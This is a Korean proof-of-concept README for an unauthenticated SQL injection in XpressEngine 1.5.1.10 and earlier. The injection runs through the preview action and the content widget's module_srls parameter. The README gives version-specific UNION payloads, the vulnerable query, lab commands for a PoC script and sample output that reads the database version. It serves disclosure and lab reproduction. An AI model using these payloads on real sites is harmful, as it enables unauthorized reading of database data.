# XE 1.x 미리보기 위젯 실행 → content 위젯 SQL 삽입 (PoC)
|item|detail|
|--|--|
| Product | XpressEngine(XE) |
| Version | 1.5.1.10 or below |
| Platform | PHP web application (OS independent)  |
| Tested On | XE 1.4.5.5 / 1.5.0.8 / 1.5.1.10, PHP 5.6.40, MySQL 5.5.62, Docker |
| Date | 2026-12-30 |
| Attack Vector | Network |

**로그인 없이** 게시물 미리보기에 위젯 코드를 넣어 실행시키고,
그 위젯의 `module_srls` 값을 통해 SQLi가 가능

| | 내용 | 영향 버전 | 수정 |
|---|---|---|---|
| 위젯 취약점 | 미리보기(`dispDocumentPreview`)가 요청의 `content`를 그대로 출력하고, 그 안의 위젯 코드를 누구에게나 실행 | 1.8.34 이하 | 1.8.35, [`20b897f`](https://github.com/xpressengine/xe-core/commit/20b897feea63ff2a6645092d0954aab67b487fec) (XEVE-17-019, 2017-04-13) |
| slqi | content 위젯이 `module_srls`를 `in` 조건에 넘기고, 필터 없이 쿼리 빌드 | 1.5.1.10 이하 | [`593fee7`](https://github.com/xpressengine/xe-core/commit/593fee7b9f666ada20b5d6d75ded3142ae738a1f) (Issue 1627, 2012-03-07), [`98ea5e3`](https://github.com/xpressengine/xe-core/commit/98ea5e352a3ea8ca22942b54d2138626d6037431) |


## 원리

1. `index.php?module=document&act=dispDocumentPreview&content=...` 는 권한 검사 없이 `content`를 페이지에 출력
2. [출력 단계에서 위젯 모듈이 `<img widget="...">` 코드를 찾아 실행 (관리자가 페이지에 넣는 코드로 인지했으리라 추측)](https://github.com/xpressengine/xe-core/blob/e6e93c40a94e7015e7a8a66e71e4198e617e25e3/modules/widget/widget.controller.php#L237-L280)
3. [content 위젯은 `module_srls` 속성을 `widgets.content.getMids` 쿼리의 `in` 조건에 inject](https://github.com/xpressengine/xe-core/blob/e6e93c40a94e7015e7a8a66e71e4198e617e25e3/widgets/content/content.class.php#L94-L95) ([`getMids.xml` L19](https://github.com/xpressengine/xe-core/blob/e6e93c40a94e7015e7a8a66e71e4198e617e25e3/widgets/content/queries/getMids.xml#L19))

```sql
-- 1.4.x
select modules.site_srl, modules.module_srl, modules.mid, modules.browser_title, sites.domain
  from xe_modules as modules left join xe_sites as sites on ((sites.site_srl = modules.site_srl))
 where (modules.module_srl in (<module_srls>))

-- 1.5.0 ~ 1.5.1.10
 where `modules`.`module_srl` in (<module_srls>)
```

4. [in 은 값이 배열이 아니면 그대로 리턴](https://github.com/xpressengine/xe-core/blob/e6e93c40a94e7015e7a8a66e71e4198e617e25e3/classes/db/DB.class.php#L453-L463)
5. [리턴되는 값이 문자열로 이어붙어짐, 즉 in 자체에 취약점이 있음](https://github.com/xpressengine/xe-core/blob/e6e93c40a94e7015e7a8a66e71e4198e617e25e3/classes/db/DB.class.php#L537-L538)

6. `union`으로 가짜 모듈 행을 만들어서 `browser_title` 자리에 넣은 값이 목록의 게시판 이름으로 화면에 나오도록 쿼리 조작 가능. (`show_browser_title="Y"`). 

| 버전 | `module_srls` (sqli test) |
|---|---|
| 1.4.x | `0)) union select 0,<모듈번호>,0x71,version(),0#` |
| 1.5.0 ~ 1.5.1.10 | `0)union(select(0),<모듈번호>,0x71,version(),0)#` |

`version()` 자리에 다른 식을 넣으면 DB 계정 권한 안에서 임의의 SELECT가 가능합니다.


## PoC

```bash
docker compose up --build -d
docker compose logs | grep "lab:" # wait until both lines show "XE installed"

python3 poc.py http://127.0.0.1:8201   # 1.4.5.5
python3 poc.py http://127.0.0.1:8202   # 1.5.1.10
python3 poc.py http://127.0.0.1:8202 --expr "select concat(user(),0x20,database())"

docker compose down -v
```

Example output (1.5.1.10):

```
[+] The widget executes in the preview without logging in
[+] SQL injection confirmed (1.5 style): the sleep(3) request took 3.0s (normally 0.0s)
[+] Read from module_srl 63: version() = 5.5.62
```

## Warning

Use this only against reproduction environments you have set up yourself or targets you have explicit authorization to test. Using it on someone else's system without permission is illegal.
The reproduction environment is deliberately vulnerable, outdated software, so do not expose it publicly.
